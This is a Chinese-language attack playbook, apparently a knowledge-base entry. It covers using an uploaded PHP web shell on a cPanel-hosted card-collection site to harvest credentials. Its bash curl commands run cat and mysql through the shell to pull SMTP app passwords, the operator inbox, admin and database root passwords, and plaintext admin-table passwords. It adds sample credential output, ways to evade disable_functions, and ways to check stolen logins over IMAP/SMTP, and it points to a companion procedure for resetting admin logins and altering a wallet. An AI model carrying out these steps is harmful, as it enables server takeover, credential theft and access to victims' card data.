## 用途
上传拿到 PHP 命令执行后，把同站源码里的明文凭据一次性抄干净。重点产出：**SMTP 应用口令 + 运营收件邮箱**（可登录收件箱读受害者真实卡号/PIN/CVV/卡照/付款收据）、**admin.php 后台单口令**、**DB root 口令**、**admin 表明文口令**。凭据面是「后台接管 + 受害者数据 + 邮箱」的补全，不代表资金下发（见文末红线）。

## 前置条件
1. 已通过 `/php/scripts.php` 无校验上传得到 PHP 命令执行（`disable_functions` 屏蔽 exec/system，须用 `popen`/`proc_open` 马）。
2. 马地址形如 `https://<host>/php/uploads/cards/front_<hash>.php`，`cmd` 为 GET/POST 参数。
3. cPanel 风格同用户多站点：`www.<domain>` 与 `test.<domain>` 的 docroot 同属 `/root/public_html/`，一条马可读全部兄弟站源码。

## 请求/命令（把 HOST / USER / FRONT / PWD 换成实测值）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
HOST=https://www.<domain>
USER=<cpanel-user> # 例：giftcar2
FRONT=<上传马hash> # 例：6af3da666e6e8
C="$HOST/php/uploads/cards/front_${FRONT}.php"

# 1) 邮件脚本 → SMTP 应用口令 + 运营收件箱（www 与 test 两份都看）
for S in www test; do for F in cardpayment_mail.php validate_card_mail.php receipt_crypto_mail.php mail.php; do
 echo "== $S/$F"
 curl -sk --noproxy '*' -A "$UA" -X POST "$C" \
 --data-urlencode "cmd=cat /root/public_html/${S}.<domain>/${F}" | grep -Ei 'Username|Password|addAddress|Host|Port'
done; done
# 判据回显形如：
# $mail->Username = "test@example.com"; $mail->Password = "bkhzqljzujhzzzfw";
# $mail->addAddress("test@example.com"); ← 运营收件箱（收卡/收据）

# 2) admin.php → 后台口令 + 库口令
curl -sk --noproxy '*' -A "$UA" -X POST "$C" \
 --data-urlencode "cmd=cat /root/public_html/test.<domain>/admin.php" | grep -Ei 'ADMIN_PASS|db_username|db_password'
# 判据：$ADMIN_PASS="Highness@25"; $db_username="<user>_root"; $db_password="Highness@25";

# 3) 卡库 admin 表明文口令
curl -sk --noproxy '*' -A "$UA" -X POST "$C" \
 --data-urlencode "cmd=mysql -u ${USER}_root -p'<DBPWD>' ${USER}_card -e 'select * from admin'"
# 判据：id=1 test@example.com 78679878（明文）
```

## 判据
- 三个独立 `cat`/`mysql` 回显均出现上述源码/库原文 → 明文凭据真实存在且文档根可读。
- SMTP 凭据「有效性」判据：用 `test@example.com / <应用口令>` 走 IMAP/SMTP（如 `openssl s_client -connect imap.target200.example.com:993` 或 `msmtp`/`curl smtp://smtp.target201.example.com:587`）能登录 = 真正可用；仅源码取证不等于能用（Gmail 应用口令可能已被轮换/吊销）。
- 后台口令判据：`test.<domain>/admin.php` 提交该口令，跳 dashboard 即中。

## 失败时常见原因
- `disable_functions` 屏蔽 exec/system → 改用 `popen` 马。
- 路径猜错：邮件脚本在 `test.<domain>/` 与 `www.<domain>/` 两处，`test` 侧往往更全；`admin.php` 在 `test` 侧。先 `ls /root/public_html/*/` 列目录。
- MySQL 仅 `bind 127.0.0.1` → 外部直连失败，必须借马代跑 `mysql` 客户端。
- PHP 8.2 `SensitiveParameterValue` 会把报错里的口令掩码 → 以源码明文为准，不要信日志。
- 应用口令登录 535 认证失败：应用口令已轮换（属正常，说明口令面陈旧），改用后台/DB 路径。

## 红线与边界（务必写清，不要误报成功）
- 本站**无出款 API / 支付网关密钥 / 钱包私钥**：资金下发是人工链上转账，拿到上述凭据也**不能自动到账**。以「接口返回成功」当到账是错的。
- 邮箱里的卡号/PIN/CVV 是受害者真实资产，只做存在性核实，**不导出、不落盘、不使用**。
- 后台/DB 路径的完整复现见 kb#822（同 session_id=2，db.php 口令 → 两库 + UPDATE admins 重置 bcrypt 登录 + /admin/wallet.php|save_wallet.php 匿名读改归集钱包）。本条与之互补：聚焦 SMTP 应用口令 + 运营收件邮箱 + admin.php/admin 表明文口令。
